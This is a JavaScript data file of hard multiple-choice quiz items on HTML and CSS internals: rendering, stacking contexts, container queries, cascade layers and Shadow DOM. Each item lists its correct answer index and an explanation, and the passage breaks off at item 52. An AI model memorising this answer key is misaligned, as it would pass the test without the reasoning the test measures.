export const MCQS = [
  {
    id: "html-css-hard-mcq-001",
    number: 1,
    refQuestionId: "html-css-hard-001",
    topic: "Critical Rendering Path",
    question: "Which DOM nodes are OMITTED when the browser constructs the Render Tree from DOM + CSSOM?",
    options: [
      "Elements with `opacity: 0` and `visibility: hidden`",
      "Elements inside `<main>` with `position: absolute`",
      "Non-visual elements (`<head>`, `<script>`) and elements with `display: none`",
      "Elements with `overflow: hidden`"
    ],
    correctIndex: 2,
    explanation: "`visibility: hidden` and `opacity: 0` still occupy layout boxes in the Render Tree, whereas `display: none`, `<head>`, and `<script>` are excluded completely."
  },
  {
    id: "html-css-hard-mcq-002",
    number: 2,
    refQuestionId: "html-css-hard-002",
    topic: "Critical Rendering Path",
    question: "Why does the browser pause executing a synchronous inline `<script>` appearing right after `<link rel=\"stylesheet\" href=\"app.css\">`?",
    code: `<link rel="stylesheet" href="app.css" />
<script>
  const w = document.body.offsetWidth;
</script>`,
    language: "html",
    options: [
      "Stylesheets share the same JS parser thread",
      "CSS files automatically execute embedded JS",
      "Scripts cannot access `document.body` unless CSS finishes",
      "The script might query computed styles or layout geometry (`getComputedStyle`, `offsetWidth`), so CSSOM must complete first"
    ],
    correctIndex: 3,
    explanation: "CSS is script-blocking because synchronous JavaScript expects accurate CSSOM and computed layout values when reading styles."
  },
  {
    id: "html-css-hard-mcq-003",
    number: 3,
    refQuestionId: "html-css-hard-003",
    topic: "Critical Rendering Path",
    question: "Why does an LCP hero image URL embedded only inside an external CSS `background-image: url(...)` hurt discovery compared to `<img src=\"...\">` in HTML?",
    options: [
      "The browser's HTML Preload Scanner discovers `<img src>` immediately, whereas CSS `background-image` isn't discovered until CSS downloads, parses, and matches the DOM",
      "CSS `background-image` cannot use HTTP/2",
      "Browsers decode CSS backgrounds on the JS thread",
      "`background-image` ignores browser HTTP caching"
    ],
    correctIndex: 0,
    explanation: "CSS background images hide the image URL behind a CSS fetch + style calculation waterfall, delaying LCP discovery."
  },
  {
    id: "html-css-hard-mcq-004",
    number: 4,
    refQuestionId: "html-css-hard-004",
    topic: "Critical Rendering Path",
    question: "Which CSS property change skips BOTH Layout (Reflow) and Paint, updating purely on the GPU Compositor?",
    options: [
      "`background-color`",
      "`transform`",
      "`border-radius`",
      "`height`"
    ],
    correctIndex: 1,
    explanation: "Changing `transform` (or `opacity`) on a composited layer bypasses Layout and Paint completely, running directly in Composite."
  },
  {
    id: "html-css-hard-mcq-005",
    number: 5,
    refQuestionId: "html-css-hard-005",
    topic: "Critical Rendering Path",
    question: "What performance bug does this JavaScript loop cause?",
    code: `items.forEach((el) => {
  el.style.width = el.parentElement.offsetWidth + "px";
});`,
    language: "javascript",
    options: [
      "Memory leak in closures",
      "Shadow DOM boundary violation",
      "Layout thrashing (forced synchronous layout) from alternating style writes and `offsetWidth` reads every iteration",
      "CSSOM invalidation error"
    ],
    correctIndex: 2,
    explanation: "Writing `el.style.width` invalidates layout, and reading `offsetWidth` in the next iteration forces synchronous reflow immediately inside the loop."
  },
  {
    id: "html-css-hard-mcq-006",
    number: 6,
    refQuestionId: "html-css-hard-006",
    topic: "Critical Rendering Path",
    question: "Why is setting `* { will-change: transform; }` globally across a page harmful?",
    options: [
      "It disables all CSS `transition` timings",
      "It breaks `box-sizing: border-box`",
      "It blocks the Preload Scanner",
      "Every element gets promoted to its own GPU compositor texture, consuming massive VRAM and slowing compositing"
    ],
    correctIndex: 3,
    explanation: "`will-change` allocates dedicated GPU layer memory per matched element and creates stacking contexts; use it sparingly on elements about to animate."
  },
  {
    id: "html-css-hard-mcq-007",
    number: 7,
    refQuestionId: "html-css-hard-007",
    topic: "Critical Rendering Path",
    question: "What causes 'implicit compositing' (compositor layer explosion)?",
    options: [
      "Non-composited elements overlapping above a lower-z-index animated/composited element must also be promoted to GPU layers",
      "Using more than 3 `@font-face` rules",
      "Nesting CSS Grid inside Flexbox",
      "Using `calc()` inside `grid-template-columns`"
    ],
    correctIndex: 0,
    explanation: "Any element painting on top of a GPU-composited element gets implicitly promoted to its own layer so the compositor can composite them in correct order."
  },
  {
    id: "html-css-hard-mcq-008",
    number: 8,
    refQuestionId: "html-css-hard-008",
    topic: "Critical Rendering Path",
    question: "Why should `content-visibility: auto` always be paired with `contain-intrinsic-size`?",
    options: [
      "Otherwise `content-visibility: auto` is ignored by browsers",
      "Skipped off-screen elements collapse to `0px` height without `contain-intrinsic-size`, causing scrollbar jitter as you scroll",
      "`contain-intrinsic-size` enables GPU text rendering",
      "Without it, `<img>` tags inside won't decode"
    ],
    correctIndex: 1,
    explanation: "`contain-intrinsic-size: auto 500px` supplies a placeholder height while off-screen layout is skipped, keeping scrollbar proportions stable."
  },
  {
    id: "html-css-hard-mcq-009",
    number: 9,
    refQuestionId: "html-css-hard-009",
    topic: "Critical Rendering Path",
    question: "What does `contain: content;` combine?",
    options: [
      "`size` and `layout`",
      "`size`, `layout`, `paint`, and `style` (`strict`)",
      "`layout`, `paint`, and `style` (omitting `size` so height doesn't collapse to 0)",
      "`paint` only"
    ],
    correctIndex: 2,
    explanation: "`contain: content` equals `layout paint style`, isolating internal layout/paint without collapsing intrinsic `auto` dimensions like `size` containment does."
  },
  {
    id: "html-css-hard-mcq-010",
    number: 10,
    refQuestionId: "html-css-hard-015",
    topic: "Critical Rendering Path",
    question: "How do `@font-face` descriptors `size-adjust`, `ascent-override`, and `descent-override` reduce CLS?",
    options: [
      "They compress `.woff2` files on the client",
      "They disable fallback fonts completely",
      "They convert static fonts into variable fonts",
      "They align a local fallback font's line metrics and glyph advance widths to match the web font, preventing reflow on swap"
    ],
    correctIndex: 3,
    explanation: "Matching fallback font dimensions to the target web font means text boxes occupy virtually identical space before and after the swap."
  },
  {
    id: "html-css-hard-mcq-011",
    number: 11,
    refQuestionId: "html-css-hard-016",
    topic: "Critical Rendering Path",
    question: "How does `unicode-range` inside multiple `@font-face` declarations optimize font downloads?",
    options: [
      "The browser only downloads a font subset file if the DOM actually contains characters within its `unicode-range`",
      "It forces all subsets to preload eagerly",
      "It strips bold glyphs at runtime",
      "It blocks non-ASCII characters from rendering"
    ],
    correctIndex: 0,
    explanation: "Subsetting fonts by script (Latin, Cyrillic, etc.) via `unicode-range` ensures unused character subsets are never downloaded."
  },
  {
    id: "html-css-hard-mcq-012",
    number: 12,
    refQuestionId: "html-css-hard-017",
    topic: "Critical Rendering Path",
    question: "What does calling `await img.decode()` accomplish before appending a large dynamic `<img>` to the DOM?",
    options: [
      "Downloads the image over HTTP/3",
      "Decompresses the image bitmap asynchronously off the paint frame so mounting doesn't stutter the main thread",
      "Converts JPEG bytes to WebP",
      "Generates responsive `srcset` URLs"
    ],
    correctIndex: 1,
    explanation: "`img.decode()` returns a Promise resolving once the compressed image is decoded into a ready-to-paint bitmap."
  },
  {
    id: "html-css-hard-mcq-013",
    number: 13,
    refQuestionId: "html-css-hard-019",
    topic: "Formatting & Stacking Contexts",
    question: "Which CSS declaration establishes a new Block Formatting Context (BFC) WITHOUT clipping `box-shadow` or breaking `position: sticky`?",
    options: [
      "`overflow: hidden;`",
      "`overflow: auto;`",
      "`display: flow-root;`",
      "`position: relative;`"
    ],
    correctIndex: 2,
    explanation: "`display: flow-root` creates a clean BFC specifically without scroll-container or overflow-clipping side effects."
  },
  {
    id: "html-css-hard-mcq-014",
    number: 14,
    refQuestionId: "html-css-hard-022",
    topic: "Formatting & Stacking Contexts",
    question: "Why does an `<img src=\"photo.jpg\">` inside a tight wrapper `<div>` often leave a 3–4px gap below the image?",
    code: `<div style="border: 1px solid red;">
  <img src="photo.jpg" width="200" height="100" />
</div>`,
    language: "html",
    options: [
      "Browsers add a default `margin-bottom: 4px` to `<img>`",
      "HTML5 reserves space for `<figcaption>`",
      "Subpixel rounding in `border-box`",
      "`<img>` defaults to `display: inline` and `vertical-align: baseline`, reserving descender space below the text baseline"
    ],
    correctIndex: 3,
    explanation: "Because `<img>` aligns to the text baseline by default, space for descenders (`g`, `p`, `y`) remains underneath until you set `display: block` or `vertical-align: middle`."
  },
  {
    id: "html-css-hard-mcq-015",
    number: 15,
    refQuestionId: "html-css-hard-023",
    topic: "Formatting & Stacking Contexts",
    question: "Which CSS declaration creates a new Stacking Context even when `position: static` and `z-index: auto`?",
    options: [
      "`opacity: 0.99;`",
      "`margin: 0 auto;`",
      "`overflow: hidden;`",
      "`display: block;`"
    ],
    correctIndex: 0,
    explanation: "`opacity < 1`, `transform` (non-`none`), `filter`, `isolation: isolate`, and `contain: paint|layout` all create stacking contexts without `position`."
  },
  {
    id: "html-css-hard-mcq-016",
    number: 16,
    refQuestionId: "html-css-hard-024",
    topic: "Formatting & Stacking Contexts",
    question: "In this CSS, why does `.banner` paint ON TOP of `.dropdown` despite `.dropdown` having `z-index: 9999`?",
    code: `.header   { position: relative; z-index: 1; }
.dropdown { position: absolute; z-index: 9999; } /* Child of .header */
.banner   { position: relative; z-index: 2; }    /* Sibling of .header */`,
    language: "css",
    options: [
      "`position: relative` always beats `position: absolute`",
      "`.header` creates a stacking context at `z-index: 1`, trapping `.dropdown` inside it behind `.banner` (`z-index: 2`)",
      "`z-index` values above `1000` wrap around to `0`",
      "`.dropdown` requires `will-change: z-index`"
    ],
    correctIndex: 1,
    explanation: "Stacking contexts are atomic: `.dropdown`'s `9999` only competes inside `.header` and cannot escape `.header`'s rank of `1` against `.banner`'s `2`."
  },
  {
    id: "html-css-hard-mcq-017",
    number: 17,
    refQuestionId: "html-css-hard-025",
    topic: "Formatting & Stacking Contexts",
    question: "Why does `<dialog>.showModal()` always paint above every `z-index: 2147483647` element on the page?",
    options: [
      "It injects `z-index: Infinity` inline",
      "It clones itself into a separate browser window",
      "It promotes the dialog into the browser's Top Layer above the root stacking context",
      "It sets `display: none` on `<body>`"
    ],
    correctIndex: 2,
    explanation: "The Top Layer renders outside and above the entire document stacking hierarchy."
  },
  {
    id: "html-css-hard-mcq-018",
    number: 18,
    refQuestionId: "html-css-hard-026",
    topic: "Formatting & Stacking Contexts",
    question: "What breaks when you add `transform: translateY(0);` to a page `<main>` wrapper containing a `position: fixed` modal?",
    options: [
      "The modal becomes invisible",
      "`z-index` on the modal is ignored",
      "The modal ignores `box-sizing`",
      "`transform` turns `<main>` into the containing block for `position: fixed` descendants, pinning the modal to `<main>` instead of the viewport"
    ],
    correctIndex: 3,
    explanation: "Any non-`none` `transform`, `filter`, `perspective`, or `contain: layout|paint` on an ancestor traps `position: fixed` children relative to that ancestor."
  },
  {
    id: "html-css-hard-mcq-019",
    number: 19,
    refQuestionId: "html-css-hard-027",
    topic: "Formatting & Stacking Contexts",
    question: "Inside a block container that is `400px` wide and `200px` tall, what pixel value does `padding-top: 50%;` on a child block compute to?",
    code: `.parent { width: 400px; height: 200px; }
.child  { padding-top: 50%; }`,
    language: "css",
    options: [
      "`200px` (because percentage vertical `padding`/`margin` resolves against the containing block's WIDTH)",
      "`100px` (50% of parent height)",
      "`0px`",
      "`300px`"
    ],
    correctIndex: 0,
    explanation: "In CSS block formatting, percentage `padding-top`, `padding-bottom`, `margin-top`, and `margin-bottom` always resolve against the containing block's inline width (`50% of 400px = 200px`)."
  },
  {
    id: "html-css-hard-mcq-020",
    number: 20,
    refQuestionId: "html-css-hard-028",
    topic: "Formatting & Stacking Contexts",
    question: "Within a single stacking context, which paints FIRST (farthest in the back)?",
    options: [
      "Normal-flow block children",
      "Descendant stacking contexts with negative `z-index` (above the root's background/borders)",
      "Inline text and `inline-block` elements",
      "Positioned children with `z-index: 0`"
    ],
    correctIndex: 1,
    explanation: "After the stacking context root's own background/borders, negative `z-index` stacking contexts paint before normal-flow blocks, floats, inline content, and `z-index: 0`/positive layers."
  },
  {
    id: "html-css-hard-mcq-021",
    number: 21,
    refQuestionId: "html-css-hard-029",
    topic: "Formatting & Stacking Contexts",
    question: "A `position: sticky; top: 1rem;` sidebar column inside a `display: flex` row refuses to stick when scrolling. Why?",
    options: [
      "`position: sticky` cannot work inside `display: flex`",
      "Flex items require `position: fixed` fallback",
      "Flex items default to `align-items: stretch`, stretching the sidebar to match the tall main column so it has zero room to slide; add `align-self: flex-start`",
      "`top` must use `px` instead of `rem`"
    ],
    correctIndex: 2,
    explanation: "When a sticky element stretches to the full height of its parent track/flex row, it has no vertical travel room—`align-self: start` fixes it."
  },
  {
    id: "html-css-hard-mcq-022",
    number: 22,
    refQuestionId: "html-css-hard-030",
    topic: "Formatting & Stacking Contexts",
    question: "Why is `overflow-x: clip;` preferred over `overflow-x: hidden;` on a page wrapper when descendants use `position: sticky`?",
    options: [
      "`overflow-x: hidden` disables CSS Grid",
      "`overflow-x: clip` creates a faster GPU layer",
      "`overflow-x: hidden` only clips left overflow",
      "`overflow-x: hidden` creates a scroll container that breaks `position: sticky`, whereas `overflow-x: clip` clips visually without creating a scroll container"
    ],
    correctIndex: 3,
    explanation: "`overflow: clip` clips overflowing pixels without turning the box into a programmatic scroll container, keeping `position: sticky` intact."
  },
  {
    id: "html-css-hard-mcq-023",
    number: 23,
    refQuestionId: "html-css-hard-031",
    topic: "Formatting & Stacking Contexts",
    question: "Which CSS property prevents the horizontal page jump caused when opening a modal sets `overflow: hidden` on `<body>` and hides the scrollbar?",
    options: [
      "`scrollbar-gutter: stable;`",
      "`overscroll-behavior: none;`",
      "`contain: size;`",
      "`overflow-anchor: none;`"
    ],
    correctIndex: 0,
    explanation: "`scrollbar-gutter: stable` reserves consistent scrollbar space even when no scrollbar is currently shown."
  },
  {
    id: "html-css-hard-mcq-024",
    number: 24,
    refQuestionId: "html-css-hard-035",
    topic: "Modern CSS & Selectors",
    question: "What does `@container (width >= 500px)` evaluate against?",
    options: [
      "The browser window `innerWidth`",
      "The inline width of the nearest ancestor with `container-type: inline-size` (or `size`)",
      "The `<html>` root width",
      "The element's own `scrollWidth`"
    ],
    correctIndex: 1,
    explanation: "Container queries respond to the dimensions of the nearest matching query container ancestor rather than the global viewport."
  },
  {
    id: "html-css-hard-mcq-025",
    number: 25,
    refQuestionId: "html-css-hard-036",
    topic: "Modern CSS & Selectors",
    question: "What happens to an auto-height wrapper `<div>` if you set `container-type: size;` instead of `container-type: inline-size;`?",
    options: [
      "Its width collapses to `0px`",
      "It switches to `display: grid`",
      "Its height collapses to `0px` (because `size` containment ignores child content height)",
      "Container queries stop matching"
    ],
    correctIndex: 2,
    explanation: "`container-type: size` applies both inline and block size containment, collapsing auto-height elements to `0px` unless an explicit height is set."
  },
  {
    id: "html-css-hard-mcq-026",
    number: 26,
    refQuestionId: "html-css-hard-037",
    topic: "Modern CSS & Selectors",
    question: "What does `font-size: 5cqi;` measure relative to?",
    options: [
      "5% of the browser viewport width",
      "5% of the element's own font size",
      "5% of `<html>` root width",
      "5% of the nearest query container's inline size"
    ],
    correctIndex: 3,
    explanation: "`cqi` stands for Container Query Inline size (`1cqi` = 1% of the query container's inline width)."
  },
  {
    id: "html-css-hard-mcq-027",
    number: 27,
    refQuestionId: "html-css-hard-039",
    topic: "Modern CSS & Selectors",
    question: "In CSS Grid, how does `grid-template-rows: subgrid;` inside `.card` align titles and footers across sibling cards?",
    code: `.grid { display: grid; grid-template-columns: repeat(3, 1fr); }
.card { display: grid; grid-row: span 3; grid-template-rows: subgrid; }`,
    language: "css",
    options: [
      "Each `.card` spans 3 parent rows and shares the parent grid's row tracks so matching internal rows stretch uniformly across all cards",
      "Each `.card` copies the parent's CSS colors",
      "It hides rows beyond 3 lines",
      "It centers cards horizontally inside `.grid`"
    ],
    correctIndex: 0,
    explanation: "Subgrid lets nested card children sit directly inside the outer parent grid's shared row tracks."
  },
  {
    id: "html-css-hard-mcq-028",
    number: 28,
    refQuestionId: "html-css-hard-041",
    topic: "Modern CSS & Selectors",
    question: "Which element receives `border-color: red;` from the rule `h2:has(+ p) { border-color: red; }`?",
    options: [
      "The `<p>` immediately following `<h2>`",
      "The `<h2>` element itself—only when immediately followed by a `<p>` sibling",
      "Both `<h2>` and `<p>`",
      "The parent container wrapping `<h2>` and `<p>`"
    ],
    correctIndex: 1,
    explanation: "`:has()` filters the subject on the left (`h2`), making `h2:has(+ p)` act as a previous-sibling selector."
  },
  {
    id: "html-css-hard-mcq-029",
    number: 29,
    refQuestionId: "html-css-hard-042",
    topic: "Modern CSS & Selectors",
    question: "Which `:has()` selector is INVALID according to the CSS Selectors Level 4 specification?",
    options: [
      "`.card:has(> img)`",
      "`form:has(:invalid)`",
      "`.card:has(.item:has(span))` (nested `:has()` inside `:has()`)",
      "`label:has(+ input:required)`"
    ],
    correctIndex: 2,
    explanation: "Nesting `:has()` inside another `:has()` (and placing pseudo-elements like `::before` inside `:has()`) is disallowed by spec to prevent cyclic/exponential matching."
  },
  {
    id: "html-css-hard-mcq-030",
    number: 30,
    refQuestionId: "html-css-hard-043",
    topic: "Modern CSS & Selectors",
    question: "What is the specificity of the nested `span` rule inside this Native CSS Nesting block?",
    code: `#hero, .card {
  & span { color: blue; }
}`,
    language: "css",
    options: [
      "`(0, 0, 1)`",
      "`(0, 1, 1)` when inside `.card` and `(1, 0, 1)` when inside `#hero`",
      "`(1, 1, 1)`",
      "`(1, 0, 1)` always, because `&` desugars to `:is(#hero, .card)`"
    ],
    correctIndex: 3,
    explanation: "In native CSS nesting, `&` wraps the parent selector list in `:is(...)`, inheriting the highest specificity (`#hero` = `1,0,0`) for every branch."
  },
  {
    id: "html-css-hard-mcq-031",
    number: 31,
    refQuestionId: "html-css-hard-044",
    topic: "Modern CSS & Selectors",
    question: "What does `@scope (.card) to (.slot) { p { color: navy; } }` do?",
    options: [
      "Styles `<p>` inside `.card`, stopping at any `.slot` boundary so nested components inside `.slot` are untouched ('donut scope')",
      "Converts `.card` into a Shadow DOM root",
      "Styles only `.slot` elements outside `.card`",
      "Applies `color: navy` globally except inside `.card`"
    ],
    correctIndex: 0,
    explanation: "`@scope (<root>) to (<limit>)` creates an upper and lower scope boundary so outer component rules don't leak into nested slots."
  },
  {
    id: "html-css-hard-mcq-032",
    number: 32,
    refQuestionId: "html-css-hard-045",
    topic: "Modern CSS & Selectors",
    question: "Why does registering `@property --progress { syntax: '<percentage>'; inherits: false; initial-value: 0%; }` allow smooth transitions on a `conic-gradient`?",
    options: [
      "It enables GPU hardware shaders automatically",
      "It gives `--progress` an explicit CSS type (`<percentage>`), enabling the browser to interpolate numeric values per frame",
      "It moves CSS gradients into a Paint Worklet",
      "It converts `--progress` into a Sass variable"
    ],
    correctIndex: 1,
    explanation: "Without `@property`, custom properties are untyped token streams that flip discretely instead of interpolating smoothly."
  },
  {
    id: "html-css-hard-mcq-033",
    number: 33,
    refQuestionId: "html-css-hard-046",
    topic: "Modern CSS & Selectors",
    question: "What pair of modern CSS features lets a `<dialog>` smoothly fade IN from `display: none` AND fade OUT before returning to `display: none`?",
    options: [
      "`@keyframes` and `will-change: display`",
      "`content-visibility: auto` and `animation-fill-mode: both`",
      "`@starting-style` (for entry from `display: none`) and `transition-behavior: allow-discrete` (for exit)",
      "`@layer` and `all: revert`"
    ],
    correctIndex: 2,
    explanation: "`@starting-style` defines initial styles on first render from `display: none`, while `allow-discrete` defers flipping `display` back to `none` until the transition completes."
  },
  {
    id: "html-css-hard-mcq-034",
    number: 34,
    refQuestionId: "html-css-hard-048",
    topic: "Modern CSS & Selectors",
    question: "Why do `animation-timeline: scroll()` animations stay smooth even when heavy JavaScript blocks the main thread?",
    options: [
      "They execute inside Web Workers",
      "They disable JavaScript event loops",
      "They pause scrolling until frames finish",
      "Scroll-driven timelines for `transform`/`opacity` run directly on the browser's Compositor thread"
    ],
    correctIndex: 3,
    explanation: "Compositor-driven scroll timelines bypass main-thread `scroll` listeners and JS frame scheduling."
  },
  {
    id: "html-css-hard-mcq-035",
    number: 35,
    refQuestionId: "html-css-hard-049",
    topic: "Modern CSS & Selectors",
    question: "What error occurs if two visible elements on the same page share an identical `view-transition-name: hero-card` during `document.startViewTransition()`?",
    options: [
      "The view transition aborts/skips because each visible `view-transition-name` in a snapshot must be unique",
      "Both elements morph into a single averaged element",
      "The browser crashes the tab",
      "Only the second element animates"
    ],
    correctIndex: 0,
    explanation: "View Transitions require every currently rendered element participating in a transition snapshot to have a unique `view-transition-name`."
  },
  {
    id: "html-css-hard-mcq-036",
    number: 36,
    refQuestionId: "html-css-hard-050",
    topic: "Modern CSS & Selectors",
    question: "How should `text-wrap: balance` and `text-wrap: pretty` be applied across typography?",
    options: [
      "`pretty` on `<h1>`–`<h3>`; `balance` on long `<p>` articles",
      "`balance` on short headings (`<h1>`–`<h3>`); `pretty` on body `<p>` paragraphs",
      "`balance` globally on `*`",
      "Both behave identically in all browsers"
    ],
    correctIndex: 1,
    explanation: "`text-wrap: balance` equalizes line lengths on short headings (capped at ~4–6 lines), whereas `text-wrap: pretty` prevents orphans on longer body paragraphs."
  },
  {
    id: "html-css-hard-mcq-037",
    number: 37,
    refQuestionId: "html-css-hard-051",
    topic: "Modern CSS & Selectors",
    question: "Which CSS property must be set for `light-dark(#fff, #111)` to evaluate dynamically?",
    options: [
      "`forced-colors`",
      "`prefers-contrast`",
      "`color-scheme` (e.g., `color-scheme: light dark`)",
      "`mix-blend-mode`"
    ],
    correctIndex: 2,
    explanation: "`light-dark()` resolves based on the element's used `color-scheme` value."
  },
  {
    id: "html-css-hard-mcq-038",
    number: 38,
    refQuestionId: "html-css-hard-053",
    topic: "Modern CSS & Selectors",
    question: "Why is `oklch()` superior to `hsl()` when generating a 10-shade design-system color palette?",
    options: [
      "`oklch()` uses fewer bytes in CSS files",
      "`oklch()` supports alpha transparency while `hsl()` does not",
      "`hsl()` cannot represent blue hues",
      "`oklch()` is perceptually uniform—keeping Lightness `L` constant yields consistent perceived brightness and WCAG contrast across hues"
    ],
    correctIndex: 3,
    explanation: "In `hsl()`, 50% lightness yellow is drastically brighter than 50% lightness blue; `oklch()` aligns numerical lightness with human perception."
  },
  {
    id: "html-css-hard-mcq-039",
    number: 39,
    refQuestionId: "html-css-hard-055",
    topic: "Cascade Architecture",
    question: "What color does `.btn` receive when `!important` appears inside two different `@layer` blocks?",
    code: `@layer base, overrides;

@layer base {
  .btn { color: black !important; }
}
@layer overrides {
  .btn { color: red !important; }
}`,
    language: "css",
    options: [
      "`black`, because for `!important` declarations, `@layer` priority REVERSES so earlier layers beat later layers",
      "`red`, because `@layer overrides` is declared second",
      "`red`, because `overrides` is alphabetically after `base`",
      "Default inherited color"
    ],
    correctIndex: 0,
    explanation: "In CSS Cascade Layers, normal rules favor later layers, whereas `!important` rules invert layer priority so earlier layers win."
  },
  {
    id: "html-css-hard-mcq-040",
    number: 40,
    refQuestionId: "html-css-hard-056",
    topic: "Cascade Architecture",
    question: "How do you import a third-party stylesheet into a low-priority `vendor` layer without editing the vendor file?",
    options: [
      "`<link rel=\"stylesheet\" href=\"vendor.css\" layer=\"vendor\" />`",
      "`@import url(\"vendor.css\") layer(vendor);`",
      "`@layer vendor { <link ...> }`",
      "`@use \"vendor.css\" as vendor;`"
    ],
    correctIndex: 1,
    explanation: "CSS `@import url(\"...\") layer(name);` wraps the entire imported stylesheet inside the named cascade layer."
  },
  {
    id: "html-css-hard-mcq-041",
    number: 41,
    refQuestionId: "html-css-hard-057",
    topic: "Cascade Architecture",
    question: "Inside `@layer components`, what does `padding: revert-layer;` roll the padding back to?",
    options: [
      "The CSS specification initial value (`0`) always",
      "The highest `@layer utilities` value",
      "The value declared in earlier layers (`reset`/`base`), or user-agent styles if none set it",
      "`padding: inherit`"
    ],
    correctIndex: 2,
    explanation: "`revert-layer` cascades backward to earlier layers in the stack without discarding reset or user-agent defaults."
  },
  {
    id: "html-css-hard-mcq-042",
    number: 42,
    refQuestionId: "html-css-hard-060",
    topic: "Cascade Architecture",
    question: "What does `field-sizing: content;` accomplish on a `<textarea>`?",
    options: [
      "Locks `<textarea>` to a fixed 4-line height",
      "Enables rich-text HTML editing",
      "Validates JSON syntax inside `<textarea>`",
      "Automatically expands and shrinks the `<textarea>` height/width to match typed text without JavaScript"
    ],
    correctIndex: 3,
    explanation: "`field-sizing: content` makes form fields (`textarea`, `input`, `select`) auto-size to their current value natively."
  },
  {
    id: "html-css-hard-mcq-043",
    number: 43,
    refQuestionId: "html-css-hard-061",
    topic: "Cascade Architecture",
    question: "What does the CSS unit `1lh` represent?",
    options: [
      "The computed `line-height` of the element",
      "1% of the largest viewport height",
      "The height of an uppercase letter `H`",
      "1% of the container's inline size"
    ],
    correctIndex: 0,
    explanation: "`lh` equals the element's computed `line-height` (`rlh` equals the root `<html>` `line-height`)."
  },
  {
    id: "html-css-hard-mcq-044",
    number: 44,
    refQuestionId: "html-css-hard-064",
    topic: "Cascade Architecture",
    question: "Where should `scroll-padding-top: 5rem;` be placed so ALL anchor jumps stay clear of a fixed header?",
    options: [
      "On every `<h2>` and `<section>` target",
      "Once on the scroll container (`html`)",
      "On the fixed `<header>` element",
      "On `<body>::before`"
    ],
    correctIndex: 1,
    explanation: "`scroll-padding-*` belongs on the scrollport container (`html`), whereas `scroll-margin-*` belongs on target children."
  },
  {
    id: "html-css-hard-mcq-045",
    number: 45,
    refQuestionId: "html-css-hard-067",
    topic: "Web Components & Shadow DOM",
    question: "Inside a Shadow DOM component, which of these CAN cross the Shadow boundary from the outer page stylesheet?",
    options: [
      "External class selectors like `.btn { background: red; }`",
      "External `* { box-sizing: border-box; }` resets",
      "Inherited properties (`color`, `font-family`) and CSS Custom Properties (`--brand-color`)",
      "External `#id` selectors"
    ],
    correctIndex: 2,
    explanation: "Shadow DOM blocks external selector matching, but inherited CSS properties and `--custom-properties` inherit across the host boundary."
  },
  {
    id: "html-css-hard-mcq-046",
    number: 46,
    refQuestionId: "html-css-hard-068",
    topic: "Web Components & Shadow DOM",
    question: "Inside a Shadow Root `<style>`, what happens when BOTH the Shadow Root (`:host { color: gray; }`) and the outer Light DOM (`my-card { color: blue; }`) style the host element?",
    code: `/* Outer page CSS */
my-card { color: blue; }

/* Inside <my-card> Shadow Root */
:host { color: gray; }`,
    language: "css",
    options: [
      "`gray` wins because Shadow DOM is closer to the component",
      "`:host` always beats outer tag selectors",
      "Both cancel out to initial black",
      "`blue` wins because outer page author styles take precedence over internal `:host` rules"
    ],
    correctIndex: 3,
    explanation: "By Shadow DOM cascade rules, normal author rules in the outer document override normal `:host` rules inside the shadow tree."
  },
  {
    id: "html-css-hard-mcq-047",
    number: 47,
    refQuestionId: "html-css-hard-069",
    topic: "Web Components & Shadow DOM",
    question: "Why does `::slotted(div) span { color: red; }` fail inside a Shadow Root stylesheet?",
    options: [
      "`::slotted()` can only target top-level direct slotted elements and cannot chain descendant combinators into Light DOM",
      "`::slotted()` only accepts `#id` selectors",
      "`::slotted()` cannot style `color`",
      "`::slotted()` requires `mode: 'closed'`"
    ],
    correctIndex: 0,
    explanation: "Shadow DOM encapsulates internal styling: `::slotted()` takes only a compound selector matching the direct slotted node, never nested descendants."
  },
  {
    id: "html-css-hard-mcq-048",
    number: 48,
    refQuestionId: "html-css-hard-070",
    topic: "Web Components & Shadow DOM",
    question: "How does a Web Component author safely allow external page CSS to style a specific internal `<button>` inside its Shadow Root?",
    options: [
      "Give the button `class=\"btn\"` and tell users to write `my-el .btn`",
      "Add `part=\"action\"` on the internal `<button>` so users can style `my-el::part(action)`",
      "Set `shadowRoot.encapsulation = false`",
      "Move the button outside the Shadow Root"
    ],
    correctIndex: 1,
    explanation: "`part=\"...\"` + `::part(...)` creates an explicit styling contract for internal shadow elements without opening up arbitrary descendant selectors."
  },
  {
    id: "html-css-hard-mcq-049",
    number: 49,
    refQuestionId: "html-css-hard-071",
    topic: "Web Components & Shadow DOM",
    question: "Why is `shadowRoot.adoptedStyleSheets = [sharedSheet]` preferred over `<style>` inside custom element templates?",
    options: [
      "`<style>` tags are invalid inside Shadow DOM",
      "`adoptedStyleSheets` bypasses CSP completely",
      "One parsed `CSSStyleSheet` instance is shared in memory across all component instances instead of re-parsing CSS per instance",
      "`adoptedStyleSheets` allows outer page classes to leak inside"
    ],
    correctIndex: 2,
    explanation: "Constructable Stylesheets parse once and share memory across thousands of Shadow Root instances."
  },
  {
    id: "html-css-hard-mcq-050",
    number: 50,
    refQuestionId: "html-css-hard-072",
    topic: "Web Components & Shadow DOM",
    question: "What problem does Declarative Shadow DOM (`<template shadowrootmode=\"open\">`) solve?",
    options: [
      "Allows CSS `::slotted()` to select nested spans",
      "Eliminates the need for `<slot>` tags",
      "Encrypts Shadow DOM markup in DevTools",
      "Enables Server-Side Rendering (SSR) of Shadow DOM with zero JS hydration delay and no FOUC"
    ],
    correctIndex: 3,
    explanation: "The HTML parser natively instantiates Declarative Shadow DOM templates during initial SSR HTML parsing before any JavaScript runs."
  },
  {
    id: "html-css-hard-mcq-051",
    number: 51,
    refQuestionId: "html-css-hard-074",
    topic: "Web Components & Shadow DOM",
    question: "Why does `<label for=\"name\">` in Light DOM fail to link to `<input id=\"name\">` inside a Web Component's Shadow Root?",
    options: [
      "ID references (`for`, `aria-labelledby`, `aria-describedby`) are scoped strictly within the same DOM/Shadow tree",
      "`id=\"name\"` is a reserved keyword",
      "`<label>` cannot associate with `<input>` inside custom elements at all",
      "`for` attributes only work on `<form>` elements"
    ],
    correctIndex: 0,
    explanation: "Shadow encapsulation isolates `id` scopes so `for` and ARIA IDREFs cannot cross the shadow boundary directly."
  },
  {
    id: "html-css-hard-mcq-052",
    number: 52,
    refQuestionId: "html-css-hard-075",
    topic: "Web Components & Shadow DOM",
    question: "Which API lets a Shadow-DOM Custom Element submit values in native `<form>` `FormData` and integrate with `checkValidity()`?",
    options: [
      "`MutationObserver`",
      "`ElementInternals` (`static formAssociated = true` + `this.attachInternals()`)",
      "`ShadowRoot.formProxy`",
      "`HTMLSlotElement.assign()`"
    ],
    correctIndex: 1,
